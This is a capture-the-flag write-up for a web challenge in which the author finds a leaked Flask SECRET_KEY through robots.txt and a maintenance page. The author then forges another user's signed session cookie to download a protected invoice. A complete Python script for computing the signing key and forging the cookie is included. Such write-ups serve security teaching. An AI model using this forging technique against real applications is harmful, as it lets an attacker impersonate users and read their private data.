# Love is a secret key

**h4ckc0n 2026**

**Category:** Web  
**Challenge:** Love is a secret key

### Overview

Shirogane secretly ordered festival supplies. The challenge asks what he bought and why he hid the purchase from Shinomiya. The store exposes an order tracker, but downloading an invoice requires a session belonging to its buyer.

My exploitation path was:

```text
Order tracker → buyer's username and user ID
    → robots.txt → exposed Flask SECRET_KEY
    → forged buyer session → invoice PDF → flag
```

### Finding the target order

I started with the public `/love/track` form, which accepts a `username` and a numeric `order_id`. Testing order IDs led me to order `1337`. The procurement notice at `/love/internal-notice` identified the account as `kaicho`, and I confirmed the corresponding details in the tracker:

```text
Order ID: 1337
Username: kaicho
User ID: 66066
Status: Dispatched
```

When I opened `/love/invoice/1337` without the buyer's session, the application redirected me to the tracker with an authentication error. I inspected a session from a legitimate test account and found that the signed `love_session` cookie contained `user_id` and `username`.

### Finding the signing key

I checked `/love/robots.txt` and found two paths outside the normal navigation:

```text
Disallow: /internal-notice
Disallow: /maintenance
```

Following `/love/maintenance` exposed the Flask session signing secret:

```text
SECRET_KEY = love_is_war
```

I verified the exposed key offline against the legitimate test session cookie. The signature matched Flask's session signing scheme with the `cookie-session` salt and HMAC-SHA1. With the key known, I could sign a new session carrying the buyer's identifiers without obtaining the buyer's password.

### Forging the buyer session

I used the exposed key and the identifiers from the tracker to forge the buyer's session. This Python script constructs the signed cookie, requests the protected invoice, and saves the returned PDF:

```python
import base64
import hashlib
import hmac
import json
import time
import urllib.request


def b64(data):
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


secret = b"love_is_war"
derived = hmac.new(secret, b"cookie-session", hashlib.sha1).digest()

payload = b64(json.dumps(
    {"user_id": 66066, "username": "kaicho"},
    separators=(",", ":"),
).encode())
timestamp = b64(int(time.time()).to_bytes(4, "big"))
message = f"{payload}.{timestamp}"
signature = b64(hmac.new(derived, message.encode(), hashlib.sha1).digest())
cookie = f"{message}.{signature}"

url = "https://h4ckc0n-playforge.chals.io/love/invoice/1337"
request = urllib.request.Request(
    url,
    headers={"Cookie": f"love_session={cookie}"},
)
with urllib.request.urlopen(request) as response:
    pdf = response.read()

open("invoice-1337.pdf", "wb").write(pdf)
print(f"Downloaded {len(pdf)} PDF bytes")
```

The forged session worked: I received the invoice PDF and found that Shirogane had ordered **100 Crimson Heart Mylar Balloons**. The buyer's note explained the secrecy:

> Deliver discreetly behind the gym before the festival bonfire.  
> Do NOT let Shinomiya see this.

### Flag

The confidential order reference on the invoice contained the flag:

```text
d4rk{k4ich0_l0v3s_Sh1n0miy4}
```

### Takeaway

The tracker gave me the account identifiers, but the exposed Flask `SECRET_KEY` was what made the bypass possible. Flask's signed client-side sessions protect against modification only while that key remains secret. Once I had it, I could create a valid cookie for the buyer and access the invoice without the buyer's credentials. The failure was not in HMAC itself; it was exposing the key used to trust client-controlled session data.
